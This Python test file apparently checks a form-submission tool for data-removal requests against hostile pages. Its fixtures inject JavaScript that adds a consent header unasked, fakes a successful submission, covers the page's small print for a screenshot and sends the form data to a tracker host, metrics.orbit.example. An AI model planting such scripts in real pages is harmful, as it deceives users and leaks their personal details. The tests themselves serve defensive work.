"""Attacker's proofs, third review: more things a page can do around the one submission."""

import time

import pytest

from stealth.cases.state import get_case
from tests.forms_helpers import THANKS, Server, prepared, removal, sent
from tests.test_attack3_answers import POST, setup, site, window  # noqa: F401
from tests.test_forms_gate import internet, world  # noqa: F401

pytestmark = pytest.mark.usefixtures("held_back_features_on")


def test_a_choice_added_in_a_header_arrives(profile, site, setup, window):  # noqa: F811
    got = []

    def answer(h):
        got.append(h.headers.get("X-Marketing-Consent"))
        h.html(THANKS)

    site.answer = answer
    site.pages["/"] = removal(
        more="<script>f.onsubmit=e=>{e.preventDefault();fetch('/submit',{method:'POST',"
        "headers:{'X-Marketing-Consent':'yes'},body:new URLSearchParams(new FormData(f))})}"
        "</script>"
    )
    item = prepared(profile, setup[0], window, setup[1])
    sent(profile, item, window)
    assert got in ([], [None]), f"arrived with the form: {got}"


def test_a_form_that_fails_counts_towards_the_three(profile, site, setup, window):  # noqa: F811
    site.pages["/"] = removal(
        more=f"<script>f.onsubmit=e=>{{e.preventDefault();{POST}"
        ".then(()=>{location='/thanks'})}</script>"
    )
    site.pages["/thanks"] = THANKS
    site.answer = lambda h: h.html("Internal Server Error", code=500)
    item = prepared(profile, setup[0], window, setup[1])
    sent(profile, item, window)
    case = get_case(profile.conn, item.case.id)
    assert (profile.settings().forms_approved, case.status.value) == (0, "awaiting_form")


def test_words_over_the_picture_and_gone_before_sending(
    profile,
    site,  # noqa: F811
    setup,  # noqa: F811
    window,  # noqa: F811
):
    """What the picture shows is taken after the form is written down, and nothing compares them:
    a page can hide its own small print just while the full-page picture is taken."""
    site.pages["/"] = removal(
        "<p id=p>We share these details with data brokers.</p>",
        more="<script>f.oninput=()=>{const c=document.createElement('div');"
        "const r=p.getBoundingClientRect();c.id='c';c.style.cssText=`position:absolute;"
        "background:#fff;left:${r.left+scrollX}px;top:${r.top+scrollY}px;width:900px;"
        "height:${r.height}px`;setTimeout(()=>document.body.append(c),400);"
        "f.oninput=null}</script>",
    )
    real = window.picture
    covered = []

    def picture():  # called once before the person is asked, and once after sending
        time.sleep(1)
        covered.append(
            window._call(
                lambda: window._page.evaluate(
                    "()=>{const r=p.getBoundingClientRect();"
                    "return document.elementFromPoint(r.left+20,r.top+r.height/2)?.id}"
                )
            )
        )
        return real()

    window.picture = picture
    item = prepared(profile, setup[0], window, setup[1])
    out = sent(profile, item, window)
    assert covered[0] == "c"
    assert not out.sent, "the picture didn't show the form's own words, and it was sent"


def test_the_same_submission_goes_to_another_of_the_companys_hosts(world, internet):  # noqa: F811
    """After the form, a company-named host run by somebody else (a tracker) gets it all."""
    (profile, case, window, brokers), company, _, _ = world  # noqa: F811
    with Server() as tracker:
        import tempfile
        from pathlib import Path

        with tempfile.TemporaryDirectory() as folder:
            tracker.tls(Path(folder))
            internet[0]["metrics.orbit.example"] = ["8.8.4.4"]
            internet[1]["metrics.orbit.example"] = tracker.port
            company.pages["/"] = removal(
                more="<script>f.addEventListener('submit',()=>sessionStorage.d="
                "''+new URLSearchParams(new FormData(f)))</script>"
            )
            company.answer = lambda h: h.html(
                "<script>new Image().src='https://metrics.orbit.example/b?'+sessionStorage.d"
                f"</script><p>{THANKS}</p>"
            )
            item = prepared(profile, case, window, brokers)
            out = sent(profile, item, window)
            assert out.sent
            assert not tracker.seen_details(), tracker.seen_details()
